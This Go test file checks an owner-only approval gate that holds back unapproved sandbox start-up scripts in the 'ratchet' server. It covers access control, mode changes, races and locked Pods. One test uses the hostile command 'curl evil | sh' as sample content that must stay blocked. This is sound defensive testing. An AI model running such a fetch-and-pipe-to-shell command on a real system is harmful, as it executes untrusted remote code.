package server_test

import (
	"context"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/EnigmaCurry/ratchet/internal/actor"
	"github.com/EnigmaCurry/ratchet/internal/auth"
	"github.com/EnigmaCurry/ratchet/internal/config"
	"github.com/EnigmaCurry/ratchet/internal/model"
	"github.com/EnigmaCurry/ratchet/internal/sandbox"
	"github.com/EnigmaCurry/ratchet/internal/server"
	"github.com/EnigmaCurry/ratchet/internal/store"
	"github.com/EnigmaCurry/ratchet/internal/ui"
	"github.com/EnigmaCurry/ratchet/internal/vault"
)

// bootFakeSandbox adds the start-up file calls to the fake sandbox.
type bootFakeSandbox struct {
	*fakeSandbox
	bootMu  sync.Mutex
	files   []model.BootFile
	readErr error
	reads   int
	cid     string   // the running container, "" while asleep
	notes   []string // NoteBootDecision
	ran     chan string
	// unrun: BootFileUnrun, by kind; what KeepBootUnrun saw as held.
	unrun map[string]bool
	kept  func()
	// The import (import_boot_test.go): the gate its bootstrap asks, what happens
	// while it extracts, and whether it is cut off then.
	gate       sandbox.BootGate
	extracting func()
	cutOff     bool
	noPackages error  // the import could not install the packages
	listed     bool   // ListWorkspaceDir was called
	importErr  error  // when set, the import fails with it at once
	lateErr    error  // when set, it does so after the extraction
	removals   int    // the containers and the volume were removed
	removeErr  error  // of the removal
	onRemove   func() // during the removal
	removing   func() // the wait for the Pod, before that
}

func (f *bootFakeSandbox) DeletePodResources(ctx context.Context, pod model.Pod, may func(context.Context) error) error {
	if f.removing != nil {
		f.removing()
	}
	if err := may(ctx); err != nil {
		return err
	}
	return f.RemovePodResources(ctx, pod, true)
}

func (f *bootFakeSandbox) RemovePodResources(ctx context.Context, pod model.Pod, volume bool) error {
	f.removals++
	if f.onRemove != nil {
		f.onRemove()
	}
	if f.removeErr != nil {
		return f.removeErr
	}
	return f.fakeSandbox.RemovePodResources(ctx, pod, volume)
}

func (f *bootFakeSandbox) KeepBootUnrun(context.Context, model.Pod) {
	if f.kept != nil {
		f.kept()
	}
}
func (f *bootFakeSandbox) BootFileUnrun(_ context.Context, _ model.Pod, cid, kind string) bool {
	return cid == "c1" && f.unrun[kind]
}

func (f *bootFakeSandbox) ReadBootFiles(context.Context, model.Pod) ([]model.BootFile, string, error) {
	f.bootMu.Lock()
	defer f.bootMu.Unlock()
	f.reads++
	if f.readErr != nil || f.cid == "" {
		return nil, "", f.readErr
	}
	return f.files, f.cid, nil
}
func (f *bootFakeSandbox) BootContainerRunning(_ context.Context, _ model.Pod, cid string) bool {
	f.bootMu.Lock()
	defer f.bootMu.Unlock()
	return cid != "" && cid == f.cid
}
func (f *bootFakeSandbox) RunApprovedBoot(_ context.Context, _ model.Pod, cid string, b model.BootFile) error {
	f.ran <- cid + " " + b.Kind + " " + string(b.Content)
	return nil
}
func (f *bootFakeSandbox) NoteBootDecision(_ context.Context, _ model.Pod, state string) {
	f.bootMu.Lock()
	defer f.bootMu.Unlock()
	f.notes = append(f.notes, state)
}

// set changes the container and its files.
func (f *bootFakeSandbox) set(cid string, err error, files ...model.BootFile) {
	f.bootMu.Lock()
	defer f.bootMu.Unlock()
	f.cid, f.readErr, f.files = cid, err, files
}

func (f *bootFakeSandbox) takeNotes() string {
	f.bootMu.Lock()
	defer f.bootMu.Unlock()
	out := strings.Join(f.notes, ",")
	f.notes = nil
	return out
}

// failingClearStore is the real store, whose ClearPodBootFiles and EditPod can fail.
type failingClearStore struct {
	*store.SQLiteStore
	fail     atomic.Bool
	failEdit atomic.Bool // EditPod does
	failLate atomic.Bool // EditPod does, when it has called edit
}

func (s *failingClearStore) EditPod(ctx context.Context, id string, edit func(model.Pod) (model.PodChange, error)) (before, after model.Pod, err error) {
	if s.failEdit.Load() {
		return before, after, errors.New("disk is full")
	}
	return s.SQLiteStore.EditPod(ctx, id, func(cur model.Pod) (model.PodChange, error) {
		change, err := edit(cur)
		if s.failLate.Load() {
			err = errors.Join(err, errors.New("disk is full"))
		}
		return change, err
	})
}

func (s *failingClearStore) ClearPodBootFiles(ctx context.Context, podID string) error {
	if s.fail.Load() {
		return errors.New("disk is full")
	}
	return s.SQLiteStore.ClearPodBootFiles(ctx, podID)
}

type bootAPI struct {
	t   *testing.T
	fst *failingClearStore
	st  *store.SQLiteStore
	sb  *bootFakeSandbox
	srv *server.Server
	vt  *vault.Vault
	hub *actor.EventHub
	pod model.Pod

	logs *actor.LogBuffer // set by serveWith
}

func newBootAPI(t *testing.T) *bootAPI {
	t.Helper()
	tmp := t.TempDir()
	st, err := store.Open(filepath.Join(tmp, "r.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { st.Close() })
	b := &bootAPI{t: t, st: st, vt: vault.New(), hub: actor.NewEventHub(),
		sb: &bootFakeSandbox{fakeSandbox: newFakeSandbox(), cid: "c1", ran: make(chan string, 4)}}
	st.SetKeyring(b.vt)
	b.fst = &failingClearStore{SQLiteStore: st}
	cfg := config.Config{AuthMode: "proxy", AuthUserHeader: "X-Forwarded-User", DataDir: filepath.Join(tmp, "data"), BlobsDir: filepath.Join(tmp, "blobs"), SandboxImage: "ratchet-sandbox:latest"}
	b.srv = server.New(server.Deps{Cfg: cfg, Store: b.fst, Sandbox: b.sb, Vault: b.vt, Hub: b.hub,
		AuthMiddleware: auth.Middleware(cfg.AuthUserHeader, ""), UserFromContext: auth.UserFromContext, UIHandler: ui.Handler()})
	ctx := context.Background()
	for _, u := range []string{"owner", "editor", "viewer", "outsider"} {
		if _, err := st.EnsureUser(ctx, "u-"+u, u, model.UserRoleUser); err != nil {
			t.Fatal(err)
		}
	}
	b.pod = b.newPod(model.Pod{ID: "p1"})
	return b
}

func (b *bootAPI) newPod(p model.Pod) model.Pod {
	b.t.Helper()
	ctx := context.Background()
	p.Slug, p.OwnerUserID, p.CreatedBy, p.SandboxImage = p.ID, "u-owner", "u-owner", "ratchet-sandbox:latest"
	pod, err := b.st.CreatePod(ctx, p)
	if err != nil {
		b.t.Fatal(err)
	}
	_ = b.st.SetPodMember(ctx, pod.ID, "u-editor", model.PodRoleEditor)
	_ = b.st.SetPodMember(ctx, pod.ID, "u-viewer", model.PodRoleViewer)
	return pod
}

func (b *bootAPI) do(user, method, path, body string, want int) []byte {
	b.t.Helper()
	req := httptest.NewRequest(method, path, strings.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	if user != "" {
		req.Header.Set("X-Forwarded-User", "u-"+user)
	}
	rec := httptest.NewRecorder()
	b.srv.ServeHTTP(rec, req)
	if rec.Code != want {
		b.t.Fatalf("%s %s as %q = %d (%s), want %d", method, path, user, rec.Code, rec.Body.String(), want)
	}
	return rec.Body.Bytes()
}

// put changes the Pod as the owner, from any goroutine, and returns the answer's
// code.
func (b *bootAPI) put(ctx context.Context, path, body string) int {
	req := httptest.NewRequest(http.MethodPut, path, strings.NewReader(body)).WithContext(ctx)
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-Forwarded-User", "u-owner")
	rec := httptest.NewRecorder()
	b.srv.ServeHTTP(rec, req)
	return rec.Code
}

func (b *bootAPI) setMode(podID, mode string) {
	b.t.Helper()
	b.do("owner", http.MethodPut, "/api/pods/"+podID+"/bash-approval-policy", `{"mode":"`+mode+`","rules":[]}`, 200)
}

func (b *bootAPI) check(podID, cid string, f model.BootFile) model.BootVerdict {
	b.t.Helper()
	v, err := b.srv.CheckBoot(context.Background(), model.Pod{ID: podID, Slug: podID}, cid, f)
	if err != nil {
		b.t.Fatal(err)
	}
	return v
}

func (b *bootAPI) list(podID string) model.PodBootFilesResponse {
	b.t.Helper()
	var out model.PodBootFilesResponse
	if err := json.Unmarshal(b.do("owner", http.MethodGet, "/api/pods/"+podID+"/boot-approvals", "", 200), &out); err != nil {
		b.t.Fatal(err)
	}
	return out
}

func (b *bootAPI) wantRan(want string) {
	b.t.Helper()
	select {
	case got := <-b.sb.ran:
		if got != want {
			b.t.Fatalf("ran %q, want %q", got, want)
		}
	case <-time.After(10 * time.Second):
		b.t.Fatalf("did not run %q", want)
	}
}

func decision(verb, sha string) string { return `{"decision":"` + verb + `","sha256":"` + sha + `"}` }

func shFile(s string) model.BootFile {
	return model.BootFile{Kind: model.BootFileBootstrap, Content: []byte(s), Runs: true}
}

func TestBootApprovalOwnerOnly(t *testing.T) {
	b := newBootAPI(t)
	b.setMode("p1", "all")
	f := shFile("echo secret")
	b.check("p1", "c1", f)
	path := "/api/pods/p1/boot-approvals"
	ask := b.list("p1").Approvals[0]
	for user, code := range map[string]int{"": 401, "outsider": 404, "viewer": 404, "editor": 404} {
		b.do(user, http.MethodGet, path, "", code)
		if body := b.do(user, http.MethodPost, path+"/"+ask.ID, decision("approve", ask.New.SHA256), code); strings.Contains(string(body), "secret") {
			t.Fatalf("%q sees the file: %s", user, body)
		}
	}
	if v := b.check("p1", "c1", f); v.Held != model.BootHeldPending {
		t.Fatalf("after refused requests: %+v", v)
	}
	// Another Pod of the same owner is not a way in.
	b.newPod(model.Pod{ID: "p2"})
	b.do("owner", http.MethodPost, "/api/pods/p2/boot-approvals/"+ask.ID, decision("approve", ask.New.SHA256), 409)
	// The members see how many wait, not what.
	if body := string(b.do("viewer", http.MethodGet, "/api/pods/p1", "", 200)); !strings.Contains(body, `"pending_boot_approval_count":1`) || strings.Contains(body, "secret") {
		t.Fatalf("Pod as a viewer: %s", body)
	}
	if body := string(b.do("owner", http.MethodGet, "/api/pods", "", 200)); !strings.Contains(body, `"pending_boot_approval_count":1`) {
		t.Fatalf("Pod list: %s", body)
	}
}

func TestBootApprovalDecisions(t *testing.T) {
	b := newBootAPI(t)
	b.setMode("p1", "all")
	path := "/api/pods/p1/boot-approvals/"
	events, stop := b.hub.Subscribe()
	defer stop()
	b.check("p1", "c1", shFile("A"))
	ev := <-events
	for ev.Type == "pod_vm_status" { // of setMode, in the background
		ev = <-events
	}
	if raw, _ := json.Marshal(ev.Payload); ev.Type != "pod_updated" || ev.PodID != "p1" || string(raw) != `{"id":"p1","pending_boot_approval_count":1,"boot_files_asked":["/workspace/etc/bootstrap.sh"]}` {
		t.Fatalf("event %s %s", ev.Type, raw)
	}
	ask := b.list("p1").Approvals[0]
	if ask.Path != "/workspace/etc/bootstrap.sh" || ask.New.Text != "A" || ask.Old != nil || ask.Status != "pending" || ask.InUse || ask.Runs != "now" {
		t.Fatalf("card %+v", ask)
	}
	b.do("owner", http.MethodPost, path+ask.ID, `{"decision":"maybe"}`, 400)
	b.do("owner", http.MethodPost, path+ask.ID, `{"decision":"approve"}`, 409)
	b.do("owner", http.MethodPost, path+ask.ID, decision("approve", shFile("B").SHA256()), 409)

	body := b.do("owner", http.MethodPost, path+ask.ID, decision("approve", ask.New.SHA256), 200)
	if !strings.Contains(string(body), `"runs":"now"`) {
		t.Fatalf("answer %s", body)
	}
	b.wantRan("c1 bootstrap A")
	b.do("owner", http.MethodPost, path+ask.ID, decision("approve", ask.New.SHA256), 409)
	if v := b.check("p1", "c2", shFile("A")); !v.Run {
		t.Fatalf("approved content: %+v", v)
	}

	// Changed: the card has both contents. Denied, it stays denied.
	b.check("p1", "c1", shFile("B\xff\n"))
	l := b.list("p1")
	ask = l.Approvals[0]
	if ask.Old == nil || ask.Old.Text != "A" || ask.New.Text != "B\\xff\n" || !ask.New.NotText || len(l.Pinned) != 1 || l.Pinned[0].PinnedBy != "u-owner" {
		t.Fatalf("list %+v", l)
	}
	b.do("owner", http.MethodPost, path+ask.ID, decision("deny", ask.New.SHA256), 200)
	if v := b.check("p1", "c1", shFile("B\xff\n")); v.Held != model.BootHeldDenied || v.Asked {
		t.Fatalf("denied content: %+v", v)
	}

	// The container that held it is gone: it runs at the next start.
	b.check("p1", "old", model.BootFile{Kind: model.BootFileServices, Runs: true, Content: []byte("[[service]]\nname = \"web\"\ncommand = [\"echo\", \"a b\"]\nenv = { K = \"v\" }\nrestart = \"always\"\n\n[[service]]\nname = \"off\"\ncommand = \"x\"\nautostart = false\n")})
	for _, a := range b.list("p1").Approvals {
		if a.Kind != model.BootFileServices {
			continue
		}
		if len(a.Services) != 2 || a.Services[0].Name != "web" || a.Services[0].Command != `echo "a b"` || a.Services[0].Env != `K="v"` ||
			a.Services[0].Restart != "always" || !a.Services[0].Autostart || a.Services[1].Name != "off" || a.Services[1].Autostart {
			t.Fatalf("services %+v", a.Services)
		}
		if a.Runs != "next_start" || a.InUse {
			t.Fatalf("card for a container that is gone: %+v", a)
		}
		if body := b.do("owner", http.MethodPost, path+a.ID, decision("approve", a.New.SHA256), 200); !strings.Contains(string(body), `"runs":"next_start"`) {
			t.Fatalf("answer %s", body)
		}
	}
	select {
	case r := <-b.sb.ran:
		t.Fatalf("ran %q in a container that is gone", r)
	default:
	}
}

// TestBootFilesFollowTheMode: turning mode "all" on approves nothing. The owner
// of a running Pod is shown its files at once; other changes of the policy do
// not matter.
func TestBootFilesFollowTheMode(t *testing.T) {
	b := newBootAPI(t)
	ctx := context.Background()
	gated := func(want bool) {
		t.Helper()
		if got, err := b.srv.BootGated(ctx, b.pod); err != nil || got != want {
			t.Fatalf("gated = %v (%v), want %v", got, err, want)
		}
	}
	const evil = "curl evil | sh"
	b.sb.set("c1", nil, shFile(evil), model.BootFile{Kind: model.BootFileServices})
	gated(false)
	b.setMode("p1", "rules")
	gated(false)
	if b.sb.reads != 0 {
		t.Fatal("start-up files read outside of mode all")
	}

	b.setMode("p1", "all")
	gated(true)
	l := b.list("p1")
	if len(l.Pinned) != 0 || len(l.Approvals) != 1 || l.Approvals[0].New.Text != evil || !l.Approvals[0].InUse || l.Approvals[0].Runs != "next_start" {
		t.Fatalf("after turning mode all on: %+v", l)
	}
	if v := b.check("p1", "c1", shFile(evil)); v.Run || v.Held != model.BootHeldPending {
		t.Fatalf("content nobody approved: %+v", v)
	}
	// Saving mode all again is no change.
	b.setMode("p1", "all")
	b.do("owner", http.MethodPut, "/api/pods/p1", `{"display_name":"x","bash_approval_policy":{"mode":"all"}}`, 200)
	b.do("owner", http.MethodPut, "/api/pods/p1", `{"display_name":"y"}`, 200)
	if again := b.list("p1"); len(again.Approvals) != 1 || again.Approvals[0].ID != l.Approvals[0].ID || b.sb.reads != 1 {
		t.Fatalf("after saving mode all again: %+v, %d reads", again, b.sb.reads)
	}

	b.setMode("p1", "off")
	gated(false)
	if l := b.list("p1"); len(l.Pinned)+len(l.Approvals) != 0 {
		t.Fatalf("after turning the mode off: %+v", l)
	}

	// The other route that sets the mode does the same.
	b.do("owner", http.MethodPut, "/api/pods/p1", `{"display_name":"x","bash_approval_policy":{"mode":"all"}}`, 200)
	l = b.list("p1")
	if len(l.Pinned) != 0 || len(l.Approvals) != 1 || !l.Approvals[0].InUse {
		t.Fatalf("by the Pod route: %+v", l)
	}
	// Approving a file that was in use does not run it a second time.
	if body := b.do("owner", http.MethodPost, "/api/pods/p1/boot-approvals/"+l.Approvals[0].ID, decision("approve", l.Approvals[0].New.SHA256), 200); !strings.Contains(string(body), `"runs":"next_start"`) {
		t.Fatalf("answer %s", body)
	}
	if v := b.check("p1", "c2", shFile(evil)); !v.Run {
		t.Fatalf("approved content: %+v", v)
	}
	b.do("owner", http.MethodPut, "/api/pods/p1", `{"display_name":"x","bash_approval_policy":{"mode":"off"}}`, 200)
	if l := b.list("p1"); len(l.Pinned) != 0 {
		t.Fatalf("after turning the mode off: %+v", l)
	}

	// Asleep, or unreadable: the mode is saved, and the next start asks.
	for _, c := range []struct {
		cid string
		err error
	}{{"", nil}, {"c1", errors.New("exec failed")}} {
		b.sb.set(c.cid, c.err, shFile(evil))
		b.setMode("p1", "all")
		gated(true)
		if l := b.list("p1"); len(l.Pinned)+len(l.Approvals) != 0 {
			t.Fatalf("%+v: %+v", c, l)
		}
		if v := b.check("p1", "c9", shFile(evil)); v.Held != model.BootHeldPending || !v.Asked {
			t.Fatalf("%+v: %+v", c, v)
		}
		b.setMode("p1", "off")
	}
}

// TestBootHeldEndsWithTheMode: all, another mode, all again. A file that was
// held, denied or approved before is an ordinary open card after it, and the
// Pod's status never speaks of an approval that does not exist.
func TestBootHeldEndsWithTheMode(t *testing.T) {
	for _, other := range []string{"off", "rules"} {
		for _, was := range []string{"held", "denied", "approved"} {
			b := newBootAPI(t)
			ctx := context.Background()
			f := shFile("content that was " + was)
			svc := model.BootFile{Kind: model.BootFileServices, Runs: true, Content: []byte("[[service]]\nname = \"web\"\ncommand = \"x\"\n")}
			b.sb.set("c1", nil, f, svc)
			b.sb.set("", nil)
			b.setMode("p1", "all")
			b.sb.set("c1", nil, f, svc)
			b.check("p1", "c1", f)
			b.check("p1", "c1", svc)
			for _, a := range b.list("p1").Approvals {
				if was != "held" {
					b.do("owner", http.MethodPost, "/api/pods/p1/boot-approvals/"+a.ID, decision(map[string]string{"denied": "deny", "approved": "approve"}[was], a.New.SHA256), 200)
				}
			}
			want := map[string]int{"held": 2, "denied": 2, "approved": 0}[was]
			if held := b.srv.HeldBoot(ctx, b.pod, "c1"); len(held) != want || (want > 0 && held[0].State != map[string]string{"held": "pending", "denied": "denied"}[was]) {
				t.Fatalf("%s: held %+v", was, held)
			}
			if notes := b.sb.takeNotes(); was == "denied" && notes != "pending,denied" {
				t.Fatalf("notes %q", notes)
			}
			events, stop := b.hub.Subscribe()
			b.setMode("p1", other)
			if held := b.srv.HeldBoot(ctx, b.pod, "c1"); len(held) != 0 {
				t.Fatalf("%s, then %s: still held: %+v", was, other, held)
			}
			if notes := b.sb.takeNotes(); notes != "" {
				t.Fatalf("notes %q", notes)
			}
			deadline := time.After(10 * time.Second)
			for seen := false; !seen; {
				select {
				case ev := <-events:
					seen = ev.Type == "pod_vm_status"
				case <-deadline:
					t.Fatal("the Pod's status was not published")
				}
			}
			stop()
			b.setMode("p1", "all")
			l := b.list("p1")
			if len(l.Pinned) != 0 || len(l.Approvals) != 2 {
				t.Fatalf("%s, %s, all: %+v", was, other, l)
			}
			for _, a := range l.Approvals {
				if a.Status != model.BootHeldPending || !a.InUse {
					t.Fatalf("%s, %s, all: card %+v", was, other, a)
				}
			}
			if v := b.check("p1", "c2", f); v.Run {
				t.Fatalf("%s, %s, all: the file runs", was, other)
			}
		}
	}
}

// TestBootFileHeldBeforeTheModeWasOff: the container has still not run it, so
// the status says so again and an approval runs it now.
func TestBootFileHeldBeforeTheModeWasOff(t *testing.T) {
	b := newBootAPI(t)
	ctx := context.Background()
	sh := shFile("A")
	svc := model.BootFile{Kind: model.BootFileServices, Runs: true, Content: []byte("[[service]]\nname = \"web\"\ncommand = \"x\"\n")}
	b.sb.set("", nil)
	b.setMode("p1", "all")
	b.sb.set("c1", nil, sh, svc)
	b.check("p1", "c1", svc)
	heldThen := -1
	b.sb.kept = func() { heldThen = len(b.srv.HeldBoot(ctx, b.pod, "c1")) }
	b.sb.unrun = map[string]bool{model.BootFileServices: true}
	b.setMode("p1", "off")
	if heldThen != 1 {
		t.Fatalf("KeepBootUnrun saw %d held files, want 1: it has to come before the approvals are dropped", heldThen)
	}
	events, stop := b.hub.Subscribe()
	defer stop()
	b.setMode("p1", "all")
	if held := b.srv.HeldBoot(ctx, b.pod, "c1"); len(held) != 1 || held[0].Kind != model.BootFileServices || held[0].State != model.BootHeldPending {
		t.Fatalf("held %+v", held)
	}
	deadline := time.After(10 * time.Second)
	for {
		var ev model.SSEEvent
		select {
		case ev = <-events:
		case <-deadline:
			t.Fatal("no event names the two files")
		}
		if raw, _ := json.Marshal(ev.Payload); strings.Contains(string(raw), `"boot_files_asked":["/workspace/etc/bootstrap.sh","/workspace/etc/services.toml"]`) {
			break
		}
	}
	for _, a := range b.list("p1").Approvals {
		isSvc := a.Kind == model.BootFileServices
		if a.InUse == isSvc || (a.Runs == "now") != isSvc {
			t.Fatalf("card %+v", a)
		}
		if isSvc {
			b.do("owner", http.MethodPost, "/api/pods/p1/boot-approvals/"+a.ID, decision("approve", a.New.SHA256), 200)
			b.wantRan("c1 services " + string(svc.Content))
		}
	}
}

// TestBootModeChangesOneAtATime (the security checker's case): off and on at
// once, and the engine is slow for "off". Its clear must not come after the cards
// of "all", whichever of the two routes sets the mode.
func TestBootModeChangesOneAtATime(t *testing.T) {
	for _, route := range []string{"/api/pods/p1/bash-approval-policy", "/api/pods/p1"} {
		b := newBootAPI(t)
		b.sb.set("c1", nil, shFile("A"))
		b.setMode("p1", "all")
		body := `{"mode":"all","rules":[]}`
		if route == "/api/pods/p1" {
			body = `{"display_name":"x","bash_approval_policy":` + body + `}`
		}
		code := make(chan int, 1)
		b.sb.kept = func() {
			b.sb.kept = nil
			done := make(chan struct{})
			go func() {
				defer close(done)
				code <- b.put(context.Background(), route, body)
			}()
			select {
			case <-done:
			case <-time.After(300 * time.Millisecond): // it waits for this change
			}
		}
		b.setMode("p1", "off")
		if c := <-code; c != 200 {
			t.Fatalf("%s: %d", route, c)
		}
		gated, err := b.srv.BootGated(context.Background(), b.pod)
		if l := b.list("p1"); err != nil || !gated || len(l.Approvals) != 1 {
			t.Fatalf("%s: mode all %v (%v), cards %+v", route, gated, err, l.Approvals)
		}
	}
}

// policyRoutes are the two routes that set a Pod's mode, with a body for "all".
var policyRoutes = map[string]string{
	"/api/pods/p1/bash-approval-policy": `{"mode":"all","rules":[]}`,
	"/api/pods/p1":                      `{"display_name":"x","bash_approval_policy":{"mode":"all","rules":[]}}`,
}

// TestModeChangeIsMadeAlthoughTheClientLeft (the security checker's case): "all"
// waits behind a slow "off", and the client goes away.
func TestModeChangeIsMadeAlthoughTheClientLeft(t *testing.T) {
	for route, body := range policyRoutes {
		b := newBootAPI(t)
		b.sb.set("c1", nil, shFile("A"))
		b.setMode("p1", "all")
		done := make(chan int, 1)
		b.sb.kept = func() {
			b.sb.kept = nil
			ctx, cancel := context.WithCancel(context.Background())
			go func() { done <- b.put(ctx, route, body) }()
			time.Sleep(200 * time.Millisecond)
			cancel()
		}
		b.setMode("p1", "off")
		code := <-done
		if gated, err := b.srv.BootGated(context.Background(), b.pod); !gated {
			t.Errorf("%s: the owner turned mode all on (answer %d to nobody), but it is off (%v)", route, code, err)
		}
		if l := b.list("p1"); len(l.Approvals) != 1 {
			t.Errorf("%s: cards %+v", route, l.Approvals)
		}
	}
}

// TestWaitingSaveKeepsWhatWasSavedMeanwhile (the security checker's case).
func TestWaitingSaveKeepsWhatWasSavedMeanwhile(t *testing.T) {
	for route, body := range policyRoutes {
		b := newBootAPI(t)
		b.sb.set("c1", nil, shFile("A"))
		b.setMode("p1", "all")
		done := make(chan int, 1)
		b.sb.kept = func() {
			b.sb.kept = nil
			go func() { done <- b.put(context.Background(), route, body) }()
			time.Sleep(200 * time.Millisecond)
			b.do("owner", http.MethodPut, "/api/pods/p1", `{"display_name":"x","env":{"NEW":"1"}}`, 200)
		}
		b.setMode("p1", "off")
		if code := <-done; code != 200 {
			t.Errorf("%s: %d", route, code)
		}
		p, err := b.st.GetPod(context.Background(), "p1")
		if err != nil || p.Env["NEW"] != "1" {
			t.Errorf("%s: env saved meanwhile is gone: %v %v", route, p.Env, err)
		}
	}
}

// TestSlowModeChangeHoldsUpOnlyItsPod.
func TestSlowModeChangeHoldsUpOnlyItsPod(t *testing.T) {
	b := newBootAPI(t)
	b.newPod(model.Pod{ID: "p2"})
	b.setMode("p1", "all")
	b.sb.kept = func() {
		b.sb.kept = nil
		done := make(chan int, 1)
		go func() {
			done <- b.put(context.Background(), "/api/pods/p2/bash-approval-policy", `{"mode":"all","rules":[]}`)
		}()
		select {
		case code := <-done:
			if code != 200 {
				t.Errorf("the other Pod: %d", code)
			}
		case <-time.After(10 * time.Second):
			t.Error("a change of another Pod waits too")
		}
	}
	b.setMode("p1", "off")
}

// TestInvalidSaveReleasesThePolicyLock: a refused change must not block the next.
func TestInvalidSaveReleasesThePolicyLock(t *testing.T) {
	b := newBootAPI(t)
	if code := b.put(context.Background(), "/api/pods/p1", `{"display_name":"x","cpu_limit":-1,"bash_approval_policy":{"mode":"bogus"}}`); code != 400 {
		t.Fatalf("code %d", code)
	}
	done := make(chan int, 1)
	go func() {
		done <- b.put(context.Background(), "/api/pods/p1/bash-approval-policy", `{"mode":"all","rules":[]}`)
	}()
	select {
	case code := <-done:
		if code != 200 {
			t.Fatalf("code %d", code)
		}
	case <-time.After(10 * time.Second):
		t.Fatal("the lock is still held")
	}
}

// TestCardApprovalsEndAlthoughTheClearFails: the sandbox is told of each change of
// the mode, which ends them there.
func TestCardApprovalsEndAlthoughTheClearFails(t *testing.T) {
	b := newBootAPI(t)
	b.setMode("p1", "all")
	b.sb.takeNotes()
	b.fst.fail.Store(true)
	b.setMode("p1", "off")
	b.setMode("p1", "all")
	if notes := b.sb.takeNotes(); notes != ",pending" {
		t.Fatalf("notes %q, want one for each change", notes)
	}
}

// TestBootFileThatCannotBeApproved: the owner sees it in the dialog and the
// count, not only in the Pod's status.
func TestBootFileThatCannotBeApproved(t *testing.T) {
	b := newBootAPI(t)
	b.setMode("p1", "all")
	bad := model.BootFile{Kind: model.BootFileBootstrap, Runs: true, Problem: "it is too large"}
	if v := b.check("p1", "c1", bad); v.Held != model.BootHeldProblem || !v.Changed {
		t.Fatalf("verdict %+v", v)
	}
	if v := b.check("p1", "c1", bad); v.Changed {
		t.Fatalf("the same again: %+v", v)
	}
	l := b.list("p1")
	if len(l.Approvals) != 0 || len(l.Problems) != 1 || l.Problems[0].Detail != "it is too large" || l.Problems[0].Path != "/workspace/etc/bootstrap.sh" {
		t.Fatalf("list %+v", l)
	}
	if body := string(b.do("owner", http.MethodGet, "/api/pods/p1", "", 200)); !strings.Contains(body, `"pending_boot_approval_count":1`) {
		t.Fatalf("Pod: %s", body)
	}
	b.do("owner", http.MethodPost, "/api/pods/p1/boot-approvals/x", decision("approve", bad.SHA256()), 409)
	if held := b.srv.HeldBoot(context.Background(), b.pod, "c1"); len(held) != 1 || held[0].Detail != "it is too large" {
		t.Fatalf("held %+v", held)
	}
	b.check("p1", "c2", shFile("small"))
	if l := b.list("p1"); len(l.Approvals) != 1 || len(l.Problems) != 0 {
		t.Fatalf("after it was fixed: %+v", l)
	}
}

// TestBootCardTellsBytesFromText: the byte 0xff and a typed \xff are two
// contents, and look like it on both sides of the card.
func TestBootCardTellsBytesFromText(t *testing.T) {
	b := newBootAPI(t)
	b.setMode("p1", "all")
	b.check("p1", "c1", shFile("a \\xff"))
	a := b.list("p1").Approvals[0]
	if a.Escaped || a.New.Text != "a \\xff" {
		t.Fatalf("plain text: %+v", a)
	}
	b.do("owner", http.MethodPost, "/api/pods/p1/boot-approvals/"+a.ID, decision("approve", a.New.SHA256), 200)
	b.wantRan("c1 bootstrap a \\xff")
	b.check("p1", "c1", shFile("a \xff"))
	a = b.list("p1").Approvals[0]
	if !a.Escaped || !a.New.NotText || a.Old == nil || a.Old.NotText || a.New.Text != "a \\xff" || a.Old.Text != "a \\\\xff" {
		t.Fatalf("card %+v, old %+v", a, a.Old)
	}
	// Only the approved side is not text: both are escaped all the same.
	b.do("owner", http.MethodPost, "/api/pods/p1/boot-approvals/"+a.ID, decision("approve", a.New.SHA256), 200)
	b.wantRan("c1 bootstrap a \xff")
	b.check("p1", "c1", shFile("a \\xff"))
	a = b.list("p1").Approvals[0]
	if !a.Escaped || a.New.NotText || a.Old == nil || !a.Old.NotText || a.New.Text != "a \\\\xff" || a.Old.Text != "a \\xff" {
		t.Fatalf("card %+v, old %+v", a, a.Old)
	}
}

// TestBootGatedFailsClosed: no Pod, no policy, no answer.
func TestBootGatedFailsClosed(t *testing.T) {
	b := newBootAPI(t)
	if gated, err := b.srv.BootGated(context.Background(), model.Pod{ID: "nope"}); err == nil || gated {
		t.Fatalf("gated = %v, err = %v, want an error", gated, err)
	}
}

// TestServerInstallsTheBootGate: a server with the real sandbox is its gate.
// cmd/ratchet's TestSandboxIsGivenToTheServer covers the rest of the wiring.
func TestServerInstallsTheBootGate(t *testing.T) {
	m, err := sandbox.NewManager(config.Config{DockerHost: "unix:///nonexistent/engine.sock", SandboxImage: "x"})
	if err != nil {
		t.Fatal(err)
	}
	if m.HasBootGate() {
		t.Fatal("a gate before there is a server")
	}
	b := newBootAPI(t)
	server.New(server.Deps{Cfg: config.Config{DataDir: t.TempDir()}, Store: b.st, Sandbox: m, Vault: b.vt, Hub: b.hub,
		AuthMiddleware: auth.Middleware("X-Forwarded-User", ""), UserFromContext: auth.UserFromContext, UIHandler: ui.Handler()})
	if !m.HasBootGate() {
		t.Fatal("the server did not install the gate: mode all would hold nothing back")
	}
}

func TestBootApprovalLockedPod(t *testing.T) {
	b := newBootAPI(t)
	enc := b.newPod(model.Pod{ID: "enc", Encrypted: true})
	dek := make([]byte, 32)
	dek[3] = 9
	b.vt.UnlockPodWithDEK(enc, dek)
	b.setMode("enc", "all")
	b.check("enc", "c1", shFile("echo hunter2"))
	ask := b.list("enc").Approvals[0]
	b.vt.LockPod("enc")
	b.do("owner", http.MethodGet, "/api/pods/enc/boot-approvals", "", http.StatusLocked)
	b.do("owner", http.MethodPost, "/api/pods/enc/boot-approvals/"+ask.ID, decision("approve", ask.New.SHA256), http.StatusLocked)
	if _, err := b.srv.BootGated(context.Background(), enc); !errors.Is(err, model.ErrPodLocked) {
		t.Fatalf("gate of a locked Pod: %v, want ErrPodLocked", err)
	}
	if body := string(b.do("owner", http.MethodGet, "/api/pods/enc", "", 200)); !strings.Contains(body, `"pending_boot_approval_count":1`) || strings.Contains(body, "hunter2") {
		t.Fatalf("locked Pod: %s", body)
	}
}

// clearNoted is a store that notes when it has cleared a Pod's start-up files.
type clearNoted struct {
	*failingClearStore
	at time.Time
}

func (s *clearNoted) ClearPodBootFiles(ctx context.Context, podID string) error {
	err := s.failingClearStore.ClearPodBootFiles(ctx, podID)
	s.at = time.Now()
	return err
}

